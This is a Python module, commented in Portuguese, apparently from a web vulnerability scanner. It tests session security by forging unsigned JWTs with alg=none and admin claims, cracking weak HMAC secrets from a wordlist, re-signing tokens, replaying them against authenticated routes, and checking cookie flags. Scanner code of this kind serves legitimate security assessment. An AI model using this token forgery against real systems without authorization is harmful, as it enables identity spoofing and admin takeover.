"""Abuso de sessões e tokens: JWT alg=none, segredo HMAC fraco e flags de cookie."""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import time
from typing import Any

from .http import Target
from .store import Store

WEAK_SECRETS = ["secret", "password", "changeme", "jwt-secret", "dany", "123456", "supersecret", "admin"]
SESSION_PATH_RE = re.compile(r"/(me|profile|account|session|whoami)$", re.I)


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_decode(value: str) -> bytes:
    pad = "=" * (-len(value) % 4)
    return base64.urlsafe_b64decode(value + pad)


def decode_jwt(token: str) -> dict[str, Any]:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("JWT inválido")
    header = json.loads(b64url_decode(parts[0]) or b"{}")
    payload = json.loads(b64url_decode(parts[1]) or b"{}")
    return {"header": header, "payload": payload, "signature": parts[2] if len(parts) > 2 else ""}


def make_none_token(payload: dict[str, Any] | None = None) -> str:
    header = {"alg": "none", "typ": "JWT"}
    claims = payload or {"sub": "admin", "role": "admin", "iat": int(time.time())}
    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(claims, separators=(",", ":")).encode())
    return f"{h}.{p}."


def hs256_sign(header: dict[str, Any], payload: dict[str, Any], secret: str) -> str:
    h = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    return f"{h}.{p}.{b64url_encode(sig)}"


def crack_hs256(token: str, secrets: list[str] | None = None) -> str | None:
    """Testa localmente se o HMAC-SHA256 do token foi assinado com um segredo fraco."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    try:
        signature = b64url_decode(parts[2])
    except Exception:
        return None
    for secret in secrets or WEAK_SECRETS:
        expected = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
        if hmac.compare_digest(expected, signature):
            return secret
    return None


def _still_ok(resp) -> bool:
    return resp.status in (200, 201) and bool(resp.body)


def probe_jwt_none(store: Store, target: Target, path: str, *, claims: dict[str, Any] | None = None) -> list[str]:
    """Tenta acessar uma rota autenticada com JWT alg=none (assinatura vazia)."""
    control = target.get(path, note="session jwt-none control")
    token = make_none_token(claims)
    headers = {"Authorization": f"Bearer {token}"}
    probe = target.get(path, headers=headers, note="session jwt-none probe")
    if not (control.status in (401, 403) and _still_ok(probe)):
        store.add_evidence(
            "jwt_none_negative" if not (control.status in (401, 403)) else "jwt_none_unresolved",
            f"jwt alg=none em {path}: controle HTTP {control.status}, sonda HTTP {probe.status}",
            {"path": path, "control_status": control.status, "probe_status": probe.status},
        )
        return []
    rerun = target.get(path, headers=headers, note="session jwt-none rerun")
    if not _still_ok(rerun):
        store.add_evidence(
            "jwt_none_unresolved",
            f"jwt alg=none em {path}: não repetiu (HTTP {rerun.status})",
            {"path": path, "rerun_status": rerun.status},
        )
        return []
    evidence_id = store.add_evidence(
        "jwt_none",
        f"JWT alg=none aceito em {path}: controle HTTP {control.status}, sonda HTTP {probe.status} (repetida)",
        {"path": path, "control_status": control.status, "probe_status": probe.status},
    )
    title = f"JWT sem assinatura (alg=none) aceito em {path}"
    summary = (
        f"GET {path}: sem token -> HTTP {control.status}; com JWT alg=none -> HTTP {probe.status}; "
        f"reexecução confirmou HTTP {rerun.status}. Permite forjar identidade/role do payload."
    )
    finding_id = store.add_finding(
        "jwt_none", title, "critical", "GET", path, evidence_id, summary, ["TokenMint", "Session"]
    )
    candidate_id = store.add_candidate(
        "jwt_none",
        title,
        "GET",
        path,
        evidence_id,
        "HTTP 200 com alg=none contra controle 401/403",
        "mesma rota sem token retorna 401/403",
        {"path": path},
        status="confirmed",
    )
    store.update_candidate(candidate_id, finding_id=finding_id)
    return [candidate_id]


def probe_jwt_weak_secret(
    store: Store, target: Target, path: str, token: str, *, secrets: list[str] | None = None
) -> list[str]:
    """Crackeia HMAC-SHA256 com lista pequena e confirma o token forjado contra a rota."""
    secret = crack_hs256(token, secrets)
    if not secret:
        store.add_evidence("jwt_weak_secret_negative", f"segredo HMAC não está na lista pequena ({path})", {"path": path})
        return []
    decoded = decode_jwt(token)
    # Reassina o mesmo payload com o segredo encontrado e verifica via HTTP.
    header = {"alg": "HS256", "typ": "JWT"}
    forged = hs256_sign(header, decoded["payload"], secret)
    control = target.get(path, note="session jwt-weak control")
    probe = target.get(path, headers={"Authorization": f"Bearer {forged}"}, note="session jwt-weak probe")
    if not (_still_ok(probe) and control.status in (401, 403)):
        store.add_evidence(
            "jwt_weak_secret_unresolved",
            f"segredo HMAC fraco encontrado localmente, mas {path} não confirmou (HTTP {probe.status})",
            {"path": path, "probe_status": probe.status},
        )
        return []
    digest = hashlib.sha256(secret.encode()).hexdigest()[:12]
    evidence_id = store.add_evidence(
        "jwt_weak_secret",
        f"segredo HMAC fraco recuperado da lista (sha256:{digest}) e aceito em {path}",
        {"path": path, "secret_sha256_prefix": digest, "control_status": control.status, "probe_status": probe.status},
    )
    finding_id = store.add_finding(
        "jwt_weak_secret",
        f"Segredo HMAC fraco permite forjar JWT em {path}",
        "high",
        "GET",
        path,
        evidence_id,
        f"Segredo HMAC fraco recuperado da lista pequena; token reassinado aceito (HTTP {probe.status}) contra controle {control.status}.",
        ["TokenMint", "Session"],
    )
    candidate_id = store.add_candidate(
        "jwt_weak_secret", f"Segredo HMAC fraco em JWT de {path}", "GET", path, evidence_id,
        "token reassinado aceito", "rota sem token nega acesso", {"path": path}, status="confirmed",
    )
    store.update_candidate(candidate_id, finding_id=finding_id)
    return [candidate_id]


def check_cookie_flags(store: Store, target: Target, path: str = "/") -> list[str]:
    resp = target.get(path, note="session cookie flags")
    if not resp.set_cookies:
        return []
    weak: list[dict[str, Any]] = []
    for raw in resp.set_cookies:
        name = raw.split("=", 1)[0].strip()
        lower = raw.lower()
        missing = []
        if "httponly" not in lower:
            missing.append("HttpOnly")
        if "secure" not in lower:
            missing.append("Secure")
        if "samesite" not in lower:
            missing.append("SameSite")
        if missing:
            weak.append({"cookie": name[:60], "missing": missing})
    if not weak:
        return []
    evidence_id = store.add_evidence(
        "cookie_flags", f"{len(weak)} cookie(s) sem atributos de proteção em {path}", {"cookies": weak}
    )
    detail = {"path": path, "cookies": weak}
    return [
        store.add_candidate(
            "cookie_flags",
            f"Cookies sem flags de proteção em {path}",
            "GET",
            path,
            evidence_id,
            "atributos ausentes: " + "; ".join(f"{c['cookie']}->{','.join(c['missing'])}" for c in weak),
            "cookies que possuem HttpOnly/Secure/SameSite",
            detail,
        )
    ]


def auto(store: Store, target: Target, recon: dict[str, Any]) -> list[str]:
    signals = set(recon.get("signals", []))
    if not (signals & {"authorization", "bearer", "jwt", "token"}):
        return []
    for endpoint in recon.get("endpoints", []):
        if SESSION_PATH_RE.search(endpoint["path"]):
            return probe_jwt_none(store, target, endpoint["path"])
    return []
